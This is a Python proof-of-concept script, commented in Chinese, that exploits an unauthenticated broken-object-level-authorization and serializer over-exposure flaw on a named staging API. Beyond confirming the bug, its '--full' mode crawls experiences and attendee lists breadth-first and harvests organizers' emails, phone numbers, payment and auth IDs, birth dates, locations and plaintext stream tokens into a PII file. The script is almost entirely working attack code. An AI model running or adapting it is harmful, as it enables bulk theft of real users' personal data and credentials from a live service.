#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Hank / apollo-staging.gethank.com —— GET /users/{uuid}/experiences 未授权
返回的 results[].organizer 使用完整(admin)序列化器，带出 email/phone/auth0_id/
stripe_id/dob/zipcode/lat/long/internal_notes/tier/user_state/明文 stream_token。

finding: task#31 / 1323 (unauthorized / BOLA + serializer over-exposure)

前置：HTTPS 可达 apollo-staging.gethank.com，无需 Cookie / Token / 账号。
用法：
  python harvest_staging.py --user-id <uuid> --pages 2          # 单点确认
  python harvest_staging.py --full --out staging_orgs_pii.jsonl # BFS 全量收割
说明：--full 会翻 /experiences 列表（数千场）拿 organizer 种子，再翻
      /experiences/{id}/attendees 扩面，对每个 uuid 打 /users/{uuid}/experiences。
"""

import argparse
import json
import sys
import time
import urllib.error
import urllib.request

BASE = "https://apollo-staging.gethank.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# 强制直连：忽略环境变量 HTTP(S)_PROXY / TUN，避免结论被代理污染
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))

# organizer 上属于「完整(admin)序列化器」才有的字段
SENSITIVE = ("email", "phone", "auth0_id", "stripe_id", "dob", "zipcode",
             "lat", "long", "internal_notes", "tier", "user_state",
             "stream_token", "admin", "zendesk_id")


def jget(path, timeout=30):
    req = urllib.request.Request(
        BASE + path, headers={"User-Agent": UA, "Accept": "application/json"})
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, json.loads(r.read().decode("utf-8", "replace"))
    except urllib.error.HTTPError as e:
        return e.code, None


def list_experiences(page=1, limit=50, direction="desc"):
    return jget("/experiences?limit=%d&page=%d&order_by=created_at&direction=%s"
                % (limit, page, direction))


def experience_detail(eid):
    return jget("/experiences/%s" % eid)


def experience_attendees(eid, page=1, limit=50):
    return jget("/experiences/%s/attendees?limit=%d&page=%d" % (eid, limit, page))


def user_experiences(uid, page=1, limit=50):
    return jget("/users/%s/experiences?limit=%d&page=%d" % (uid, limit, page))


def grab_organizer(org, bag, seen_org, seen_email, src):
    if not org:
        return
    uid = org.get("id")
    if uid and uid in seen_org:
        return
    if uid:
        seen_org.add(uid)
    email = org.get("email")
    if email:
        if email in seen_email:
            return
        seen_email.add(email)
    rec = {"source": src}
    rec.update({k: org.get(k) for k in SENSITIVE if k in org})
    bag.append(rec)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--user-id", help="只打这一个 uuid（单点确认）")
    ap.add_argument("--pages", type=int, default=2, help="每个 uuid 翻几页")
    ap.add_argument("--full", action="store_true", help="翻完活动列表并 BFS")
    ap.add_argument("--limit", type=int, default=50, help="服务端上限 50")
    ap.add_argument("--exp-pages", type=int, default=9, help="--full 时活动列表翻页数")
    ap.add_argument("--out", default="staging_orgs_pii.jsonl")
    ap.add_argument("--delay", type=float, default=0.3)
    args = ap.parse_args()

    # 步骤 0：基线 —— /experiences 匿名可读，同时收 organizer 种子
    bag, seen_org, seen_email = [], set(), set()
    queue, queued = [], set()

    st, data = list_experiences(1, args.limit, "desc")
    if st != 200 or not isinstance(data, dict) or "results" not in data:
        sys.exit("[-] /experiences 基线失败 HTTP %s\n"
                 "    常见原因：被本地代理/TUN 改写、目标已加鉴权" % st)

    total = data.get("metadata", {}).get("total_count", 0)
    print("[+] experiences total_count=%s" % total)

    pages = args.exp_pages if args.full else 1
    for d in ("desc", "asc"):
        for p in range(1, pages + 1):
            if p == 1 and d == "asc":
                st, data = list_experiences(1, args.limit, "asc")
            elif p > 1 or d == "desc":
                st, data = list_experiences(p, args.limit, d)
            if st != 200 or not data:
                break
            for row in data.get("results") or []:
                grab_organizer(row.get("organizer"), bag, seen_org, seen_email, "list")
                oid = (row.get("organizer") or {}).get("id")
                if oid and oid not in queued:
                    queued.add(oid)
                    queue.append(oid)
            if not args.full:
                break
            time.sleep(args.delay)
        if not args.full:
            break

    if args.user_id:
        queue = [args.user_id]

    print("[+] 种子 organizer uuid: %d，已从列表直取敏感记录 %d" %
          (len(queue), len(bag)))

    # 步骤 1：对每个 uuid 打嵌套路由（核心泄露点）
    probed = 0
    while queue:
        uid = queue.pop(0)
        probed += 1
        for p in range(1, (1 if args.user_id else args.pages) + 1):
            try:
                st, d = user_experiences(uid, p, args.limit)
            except Exception as e:
                print("[-] %s: %s" % (uid, e))
                break
            if st != 200 or not isinstance(d, dict):
                break   # 200 空集 = 该用户无活动；500 常见于不存在 uuid
            rows = d.get("results") or []
            for row in rows:
                exp = row.get("experience") or row
                org = exp.get("organizer") or {}
                grab_organizer(org, bag, seen_org, seen_email, "users/%s/experiences" % uid)
                if args.full and exp.get("id"):
                    # 步骤 2：扩面 —— 单场详情 + 参会者名单，补 organizer 种子
                    try:
                        st2, det = experience_detail(exp["id"])
                        if st2 == 200 and det:
                            grab_organizer(det.get("organizer"), bag, seen_org, seen_email, "detail")
                        for ap_ in range(1, 4):
                            st3, att = experience_attendees(exp["id"], ap_, args.limit)
                            if st3 != 200 or not att:
                                break
                            for a in att.get("results") or []:
                                au = a.get("user") or a
                                aid = au.get("id")
                                if aid and aid not in queued:
                                    queued.add(aid)
                                    queue.append(aid)
                    except Exception:
                        pass
            if len(rows) < args.limit:
                break
            time.sleep(args.delay)
        if probed % 20 == 0:
            print("[+] probed=%d queue=%d unique_email=%d" %
                  (probed, len(queue), len(seen_email)))

    with open(args.out, "w", encoding="utf-8") as f:
        for rec in bag:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")

    emails = {r.get("email") for r in bag if r.get("email")}
    phones = {r.get("phone") for r in bag if r.get("phone")}
    admins = [r for r in bag if r.get("admin") is True]
    print("[+] DONE probed=%d orgs=%d unique_email=%d unique_phone=%d admin=%d -> %s" %
          (probed, len(seen_org), len(emails), len(phones), len(admins), args.out))
    print("[i] 判据：organizer 带 email/phone/stream_token 任一即命中；"
          "对照 GET /users/{id} 同对象只有 public 字段。")
    print("[i] stream_token 为明文 JWT，落盘/汇报前必须脱敏。")


if __name__ == "__main__":
    main()